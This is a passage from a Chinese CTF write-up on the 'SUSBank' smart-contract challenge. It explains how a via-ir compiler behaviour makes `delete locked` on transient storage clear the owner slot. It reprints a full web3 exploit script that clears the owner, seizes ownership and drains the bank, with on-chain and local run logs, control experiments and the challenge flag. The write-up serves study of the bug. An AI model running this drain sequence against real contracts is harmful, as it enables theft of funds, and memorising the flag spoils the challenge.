- **线上指纹最初只比了「长度」**：`2951 B` 对上 via-ir 就下了结论 —— 严格说长度相同 ≠ 同一份产物 ⇒ 调整：本轮复核把落盘的 `code_target.hex` 与本地 `--via-ir` 产物**逐字节 diff**：代码体 `[0, 2908)` 完全相同，仅 2908–2939 这 32 字节的 IPFS 元数据哈希不同，尾部 `dsolcC` + 0.8.30 一致 ⇒ 判据从「长度相等」强化为「代码体相同」。
- **mock 彩排吐的是假 flag**：本地伪造的 8080 服务返回 `SUSCTF{mock_local_rehearsal_flag}`（`out/rehearsal.txt`），只能证明取旗管道可用 ⇒ 调整：mock 只用来验证「探服务 → 打三笔 → 取 flag」这条**管道**通不通，真 flag 一律以真机 `GET /flag` 回显为准，绝不拿本地假值当结论。

## 结果及验证方法

- **结果**：`susctf{lNTeR35TINg_Tr@nslENt-sTORAg3-TrOu6IE-IN-501-ZO26-10}`（60 字节），经平台提交并到账。

以下验证相互独立：

1. **编译产物级（离线，与真机无关）**：IR 里 `"delete locked"` 4/4 处的下一条都是 `storage_set_to_zero_t_uint256(0x00, 0)`，且 `--storage-layout` 给出 `owner=slot 0`、`locked` 不在持久化布局 ⇒ 机制级判据，不依赖任何运行（`evidence/01`、`build/layout.txt`）。
2. **链上只读（独立于 ①）**：线上 target runtime = **2951 B**，用落盘的 `exp/SUSBank/code_target.hex` 与本地 `--via-ir` 产物逐字节比对 → **代码体 `[0, 2908)` 完全相同**，仅 32 字节 IPFS 元数据哈希不同（线上 `fd12f5627f836a95af6e9ed8c8e6414c03c5105dcceb70ab692f346eaec4df95` vs 本地 `db82d8e70ee5a89402a6c1f9bb8ac37f0c934335da4858931d12fa6b369d3158`），尾部 `64 73 6f 6c 63 43 00 08 1e 00 33`（`dsolcC` + 0.8.30）一致；legacy 产物 4056 B（多 1105 B）对不上 ⇒ 部署流水线判定，与 ① 互为独立证据。
3. **对照实验 + 负控（独立于 ①②）**：同一个利用脚本在 via-ir 产物上 `isSolved=True`，在 legacy 产物上 `attack_solved=False`；`receive()` 裸转账负控 owner 不变 ⇒ 是**因果**而非相关（`evidence/02`、`evidence/04`）。
4. **真实链上执行 + 平台回显**：真机三笔 tx（`a1ab24ac…` / `133b89cc…` / `88a71545…`）status 全 1，`owner()` `0xcd38…` → `0x0` → player，银行 100 ETH → 0、玩家 ≈ 100.999 ETH；`GET /flag` → **HTTP 200** `{"solved":true,"flag":"susctf{…}"}`；未通关对照为 `403 {"solved": false, "message": "尚未满足通关条件。"}`（`out/solve_remote.log` 第 63 行）。
5. **字节级核验（长度 == 文件 size）**：`exp/SUSBank/code_target.hex` = **5902 字节** = 2951 × 2 ⇒ 与链上 `eth_getCode` 报出的 2951 字节严格对应（同理 `code_setup.hex` = 762 B = 381 × 2）；flag 为 **60 字节**，hex 全文

   ```
   7375736374667b6c4e546552333554494e675f5472406e736c454e742d73544f524167332d54724f753649452d494e2d3530312d5a4f32362d31307d
   ```

   头部 `7375736374667b` = `susctf{`、尾部 `7d` = `}` ⇒ 边界干净。hexdump 片段（`code_target.hex` 解码后的元数据窗口）：

   ```
   0b5c  fd 12 f5 62 7f 83 6a 95   af 6e 9e d8 c8 e6 41 4c
   0b6c  03 c5 10 5d cc eb 70 ab   69 2f 34 6e ae c4 df 95   ← 线上 IPFS 元数据哈希（本地为 db82d8e7…3158）
   0b78  ae c4 df 95 64 73 6f 6c   63 43 00 08 1e 00 33        ← "dsolcC" + 0.8.30
   ```

   > **诚实标注**：真机 `/flag` 响应体的原始文件**未单独落盘**（源记录只保留了 `{"solved":true,...}` 的转录与三笔 tx 的**前 8 位**哈希），因此第 5 条对 flag 的字节级核验是**对台账字符串的独立复算**（长度与 hex），不是对响应体文件的 size/Content-Length 核对；`code_target.hex` 那一侧的 size 核对则是**对真实落盘文件**做的。
6. **本地双路独立复现**：`evidence/02`（unlocked 路径）与 `evidence/03`（私钥签名路径，线上同款）各自跑出 `isSolved=True`，两条路径互不依赖。
7. 已按题面要求以小写前缀 `susctf{...}` 逐字提交。

## exp

出处：线上出旗脚本 `exp/seusus-ctf/273-SUSBank/exp/solve273_direct.py`（下面逐字为该文件全文，未作任何改写）。

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""273 SUSBank —— 直连容器手打三笔（跳过一切探针，只做 owner/balance 读数验证）

洞（子代理 IR 级铁证）：solc 0.8.30 --via-ir 把瞬时变量上的 `delete locked` 编成**持久化** SSTORE slot0
= `owner`。所以任何一次成功 deposit() 都把 owner 清 0 → initialize(player) 抢 owner →
onlyOwner 的 emergencyWithdraw(player) 把银行 100 ETH 提空。

用法: python solve273_direct.py
保存路径: exp/seusus-ctf/273-SUSBank/exp/solve273_direct.py
"""
import json
import sys
import time
import urllib.error
import urllib.request

from eth_utils import keccak
from web3 import Web3

BASE = "http://127.0.0.1:18082"


def http(path, method="GET", body=None, timeout=40):
    data = json.dumps(body).encode() if body is not None else None
    headers = {"Accept": "application/json"}
    if data:
        headers["Content-Type"] = "application/json"
    req = urllib.request.Request(BASE + path, data=data, headers=headers, method=method)
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.status, r.read()
    except urllib.error.HTTPError as e:
        return e.code, e.read()
    except Exception as e:
        return 0, str(e).encode()


def main():
    st, b = http("/instance")
    info = json.loads(b)
    if info.get("state") != "running":
        print("[*] POST /environment/start")
        http("/environment/start", "POST", {})
        for _ in range(60):
            time.sleep(2)
            st, b = http("/instance")
            info = json.loads(b)
            if info.get("state") == "running":
                break
            print("   waiting...", info.get("state"))
    inst = info["instance"]
    rpc = BASE + inst["rpc_path"]
    bank = inst["target_address"]
    player = inst["player_address"]
    pk = inst["player_private_key"]
    print(f"[*] rpc    = {rpc}")
    print(f"[*] bank   = {bank}")
    print(f"[*] player = {player}")

    w3 = Web3(Web3.HTTPProvider(rpc, request_kwargs={"timeout": 40}))
    acct = w3.eth.account.from_key(pk)
    print(f"[*] pk 地址 = {acct.address}   ETH={w3.from_wei(w3.eth.get_balance(acct.address),'ether')}")
    print(f"[*] 银行余额 = {w3.from_wei(w3.eth.get_balance(Web3.to_checksum_address(bank)),'ether')} ETH")

    S = {
        "owner": keccak(text="owner()")[:4],
        "deposit": keccak(text="deposit()")[:4],
        "initialize": keccak(text="initialize(address)")[:4],
        "emergencyWithdraw": keccak(text="emergencyWithdraw(address)")[:4],
    }

    def call_owner():
        r = w3.eth.call({"to": Web3.to_checksum_address(bank), "data": "0x" + S["owner"].hex()})
        return int.from_bytes(r, "big")

    def send(data, value=0, label=""):
        cp = Web3.to_checksum_address(bank)
        tx = {"from": acct.address, "to": cp, "data": data, "value": value,
              "nonce": w3.eth.get_transaction_count(acct.address), "chainId": w3.eth.chain_id}
        latest = w3.eth.get_block("latest")
        gp = w3.eth.gas_price
        if "baseFeePerGas" in latest:
            tx["maxFeePerGas"] = int(gp * 2) + 1
            tx["maxPriorityFeePerGas"] = min(gp, 2 * 10 ** 9)
        else:
            tx["gasPrice"] = gp
        try:
            tx["gas"] = max(200000, int(w3.eth.estimate_gas({"from": acct.address, "to": cp, "data": data, "value": value}) * 1.5))
        except Exception as e:
            print(f"    (estimate_gas 失败: {str(e)[:80]}) 用固定 gas")
            tx["gas"] = 500000
        signed = acct.sign_transaction(tx)
        raw = getattr(signed, "raw_transaction", None) or signed.rawTransaction
        h = w3.eth.send_raw_transaction(raw)
        rc = w3.eth.wait_for_transaction_receipt(h, timeout=180)
        print(f"[+] {label:34s} tx={h.hex()} status={rc.status} gasUsed={rc.gasUsed}")
        if rc.status != 1:
            raise RuntimeError(f"{label} reverted")
        return rc

    print(f"[*] owner(before) = {hex(call_owner())}")
    print("[1] deposit(1 wei) → 触发 delete locked（IR bug = 清 slot0/owner）")
    send("0x" + S["deposit"].hex(), value=1, label="deposit(1 wei)")
    owner_after = call_owner()
    print(f"[*] owner(after deposit) = {hex(owner_after)}")
    if owner_after != 0:
        print("[!] owner 没被清零 —— 线上不是 via-ir 构建，利用不成立")
        return 1

    print("[2] initialize(player) → 抢 owner")
    send("0x" + S["initialize"].hex() + player[2:].lower().rjust(64, "0"), label="initialize(player)")
    print(f"[*] owner(now) = {hex(call_owner())}")

    print("[3] emergencyWithdraw(player) → 提空银行")
    send("0x" + S["emergencyWithdraw"].hex() + player[2:].lower().rjust(64, "0"), label="emergencyWithdraw(player)")
    print(f"[*] 银行余额 = {w3.from_wei(w3.eth.get_balance(Web3.to_checksum_address(bank)),'ether')} ETH")
    print(f"[*] 我的余额 = {w3.from_wei(w3.eth.get_balance(acct.address),'ether')} ETH")

    for _ in range(6):
        st, b = http("/flag")
        txt = b.decode("utf-8", "replace")
        print(f"[*] GET /flag -> HTTP {st}  {txt[:300]}")
        if st == 200:
            try:
                j = json.loads(txt)
                if j.get("flag"):
                    print("\n[+] FLAG = " + j["flag"])
                    return 0
            except Exception:
                pass
        time.sleep(2)
    return 1


if __name__ == "__main__":
    sys.exit(main())
```

运行输出（**线上执行记录**，逐字转录自源 WP §3「真机执行」表与工作区根台账 `flag-ledger.md` 第 18 行；该次运行的 stdout 未单独落盘，台账只保留了 tx 的**前 8 位**哈希与状态变化，故此处不伪造成控制台文本）：

```text
步骤                                         tx            状态变化
初始                                         —             owner() = 0xcd38…（= Setup 0xCD38462d388AFb03c798488E520014E2dE7903b6），银行余额 100 ETH
1  deposit(1 wei)（calldata 0xd0e30db0）      tx a1ab24ac…  status=1  owner() → 0x0000000000000000000000000000000000000000
2  initialize(player)                        tx 133b89cc…  status=1  owner() = player
3  emergencyWithdraw(player)                 tx 88a71545…  status=1  银行 100 ETH → 0，玩家 ≈ 100.999 ETH

回显：GET /flag -> HTTP 200 {"solved":true, "flag":"susctf{lNTeR35TINg_Tr@nslENt-sTORAg3-TrOu6IE-IN-501-ZO26-10}"}
（未通关时同一端点为 403 {"solved": false, "message": "尚未满足通关条件。"}，见 out/solve_remote.log 第 63 行）
```

运行输出（**本地端到端复现**，`python exp/run_local.py`（`--via-ir` 产物）的真实回显，逐字抄自 `evidence/02_local_test_viayul_OK.txt`，3598 B，sha256 `8f32345a3d557dea7ce64af68aeab2e8ba6206a77d025940dd4be730871cb691`）：

```text
[driver] anvil up on http://127.0.0.1:8599 (pid 21892)
[*] using bytecode build: combined_viayul.json
rpc=http://127.0.0.1:8599 chainId=31337

[A] Setup=0x5FbDB2315678afecb367f032d93F642f64180aa3  SUSBank=0xa16E02E87b7454126E5E10d957A927A7F5B5d2be  (compiled with solc 0.8.30, exactly the attachment)
[A] after deploy       owner()=0x5FbDB2315678afecb367f032d93F642f64180aa3 slot0=0x5fbdb2315678afecb367f032d93f642f64180aa3  bankBal=100000000000000000000    isSolved=False
[A] deposit() calldata=0xd0e30db0 value=1 wei -> status=1 gasUsed=52820
[A] after deposit()    owner()=0x0000000000000000000000000000000000000000 slot0=0x0000000000000000000000000000000000000000000000000000000000000000  bankBal=100000000000000000001    isSolved=False
[A] initialize(player) -> status=1
[A] after initialize   owner()=0x70997970C51812dc3A010C7d01b50e0d17dc79C8 slot0=0x70997970c51812dc3a010c7d01b50e0d17dc79c8  bankBal=100000000000000000001    isSolved=False
[A] emergencyWithdraw(player) -> status=1 gasUsed=54515
[A] after emergencyW   owner()=0x70997970C51812dc3A010C7d01b50e0d17dc79C8 slot0=0x70997970c51812dc3a010c7d01b50e0d17dc79c8  bankBal=0                        isSolved=True
[A] player balance = 10100999724582542095772 wei

[B] control deployment Setup=0xe7f1725E7734CE288F8367e1Bb143E90bb3F0512 SUSBank=0xCafac3dD18aC6c6e92c921884f9E4176737C052c
[B] after deploy       owner()=0xe7f1725E7734CE288F8367e1Bb143E90bb3F0512 slot0=0xe7f1725e7734ce288f8367e1bb143e90bb3f0512  bankBal=100000000000000000000    isSolved=False
[B] raw transfer (receive(), NO guard) -> status=1
[B] after receive()    owner()=0xe7f1725E7734CE288F8367e1Bb143E90bb3F0512 slot0=0xe7f1725e7734ce288f8367e1bb143e90bb3f0512  bankBal=100000000000000000001    isSolved=False

RESULT: attack_solved=True ; control owner_untouched=True
```

运行输出（**legacy 负控**，`BUILD_JSON=combined.json python exp/run_local.py` 的真实回显，逐字抄自 `evidence/04_local_test_legacy_NOBUG_control.txt`，3504 B，仅摘录关键行）：

```text
[A] deposit() calldata=0xd0e30db0 value=1 wei -> status=1 gasUsed=52612
[A] after deposit()    owner()=0x5FbDB2315678afecb367f032d93F642f64180aa3 slot0=0x5fbdb2315678afecb367f032d93f642f64180aa3  bankBal=100000000000000000001    isSolved=False
[A] initialize(player) -> status=0
[A] emergencyWithdraw(player) -> status=0 gasUsed=24022

RESULT: attack_solved=False ; control owner_untouched=True
```

## 最终 Flag

```text
susctf{lNTeR35TINg_Tr@nslENt-sTORAg3-TrOu6IE-IN-501-ZO26-10}
```
